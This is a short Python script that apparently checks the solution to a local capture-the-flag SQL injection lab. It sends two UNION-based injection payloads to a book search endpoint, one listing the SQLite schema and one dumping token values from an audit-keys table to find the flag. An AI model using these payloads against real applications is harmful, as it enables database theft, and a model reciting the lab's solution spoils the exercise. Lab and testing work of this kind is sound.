import json
import os
import urllib.parse
import urllib.request


def _get(proxy_url: str, lab_host: str, path: str) -> dict:
    req = urllib.request.Request(f"{proxy_url}{path}", headers={"Host": lab_host})
    with urllib.request.urlopen(req, timeout=5) as resp:
        return json.loads(resp.read().decode("utf-8"))


def verify() -> None:
    proxy_url = os.environ.get("EH_PROXY_URL", "http://127.0.0.1:8080")
    lab_host = os.environ.get("EH_LAB_HOST", "sqli-ledger.labs.localhost")

    schema_payload = "' UNION SELECT name,sql,'schema',0 FROM sqlite_master WHERE type='table'--"
    schema_resp = _get(proxy_url, lab_host, "/api/books?q=" + urllib.parse.quote(schema_payload, safe=""))
    names = {item["sku"] for item in schema_resp["items"]}
    assert "archive_audit_keys" in names

    dump_payload = "' UNION SELECT label,token_value,'audit',id FROM archive_audit_keys--"
    dump_resp = _get(proxy_url, lab_host, "/api/books?q=" + urllib.parse.quote(dump_payload, safe=""))
    assert any("EH{" in str(item.get("title", "")) for item in dump_resp["items"])


if __name__ == "__main__":
    verify()
